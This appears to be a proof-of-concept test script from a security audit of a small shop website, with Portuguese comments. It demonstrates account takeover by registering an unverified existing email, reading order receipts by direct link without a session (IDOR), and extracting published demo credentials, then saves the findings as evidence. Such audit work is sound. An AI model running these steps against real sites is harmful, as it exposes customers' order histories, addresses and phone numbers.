'use strict';
/* ATAQUE 03 — Tomada de conta por email não verificado.
   Hipótese: register() aceita qualquer email e a conta passa a "ser dona"
   dos dados filtrados por esse email (histórico de encomendas, moradas),
   porque não há verificação de email nem unicidade de identidade comprovada. */
const fs = require('fs');
const path = require('path');
const { loadPage } = require('../tools/harness.js');

const OUT = path.resolve(__dirname, '..', 'evidence');
fs.mkdirSync(OUT, { recursive: true });

(async () => {
  const result = { attack: 'account-takeover-unverified-email', findings: [] };
  const VICTIM = 'marta.coelho@exemplo.pt';

  // 1. Sem sessão: registar com o email de uma cliente existente.
  const s = await loadPage('conta.html');
  const db0 = JSON.parse(s.win.localStorage.getItem('kikaus.db.v2'));
  const victimOrders = db0.orders.filter(o => o.customer.email.toLowerCase() === VICTIM);
  result.victim = { email: VICTIM, seededOrders: victimOrders.length };

  const reg = s.win.Kikaus.auth.register({ name: 'Atacante', email: VICTIM, password: 'abcdef' });
  result.registration = { ok: reg.ok, role: reg.user ? reg.user.role : null, accepted: reg.ok };

  // 2. Com essa sessão, a conta mostra o histórico de encomendas da vítima.
  const seeded = {
    'kikaus.db.v2': s.win.localStorage.getItem('kikaus.db.v2'),
    'kikaus.session.v2': s.win.localStorage.getItem('kikaus.session.v2')
  };
  const acc = await loadPage('conta.html', seeded);
  const items = [...acc.doc.querySelectorAll('#account-orders .receipt-item')];
  const listed = items.map(el => el.textContent.replace(/\s+/g, ' ').trim().slice(0, 80));
  result.exposed = {
    ordersRendered: items.length,
    sample: listed.slice(0, 3)
  };
  result.findings.push({
    id: 'F3.1',
    title: 'Registar com email alheio dá acesso ao histórico dessa pessoa',
    detail: `register() não envia nem verifica email. Registar ${VICTIM} com qualquer palavra-passe faz aparecer na conta as ${items.length} encomendas dessa cliente (referências, datas, totais).`,
    evidence: result.exposed
  });

  // 3. Prova de que a encomenda individual também é acessível pelo link (IDOR, ver 04).
  const targetOrder = victimOrders[0];
  const receipt = await loadPage('encomenda.html', null, 'ref=' + encodeURIComponent(targetOrder.ref));
  const receiptText = receipt.doc.getElementById('receipt-root').textContent.replace(/\s+/g, ' ').trim();
  result.findings.push({
    id: 'F3.2',
    title: 'Encomenda completa e endereço visíveis pelo link direto',
    detail: 'A confirmação em encomenda.html?ref=… mostra nome, morada, código postal, telefone, email e artigos sem sessão.',
    evidence: {
      ref: targetOrder.ref,
      leaksAddress: receiptText.includes(targetOrder.customer.address),
      leaksPhone: receiptText.includes(targetOrder.customer.phone)
    }
  });

  // 4. Agravante: o próprio site anuncia credenciais de demonstração na conta.html.
  const accountHtml = fs.readFileSync(path.join(__dirname, '..', '..', 'Site v3', 'conta.html'), 'utf8');
  const demo = accountHtml.match(/Cliente — ([^\s<]+) \/ ([^\s<]+)/);
  result.findings.push({
    id: 'F3.3',
    title: 'Credenciais de demonstração publicadas na própria página de conta',
    detail: 'conta.html mostra o email e a palavra-passe da dona e da cliente de exemplo. Quem publicar o site como está expõe o painel a qualquer visitante (README incluído).',
    evidence: demo ? { publishedEmail: demo[1], publishedPassword: demo[2] } : {}
  });

  fs.writeFileSync(path.join(OUT, '03-account-takeover.json'), JSON.stringify(result, null, 2));
  console.log(JSON.stringify(result, null, 2));
})();
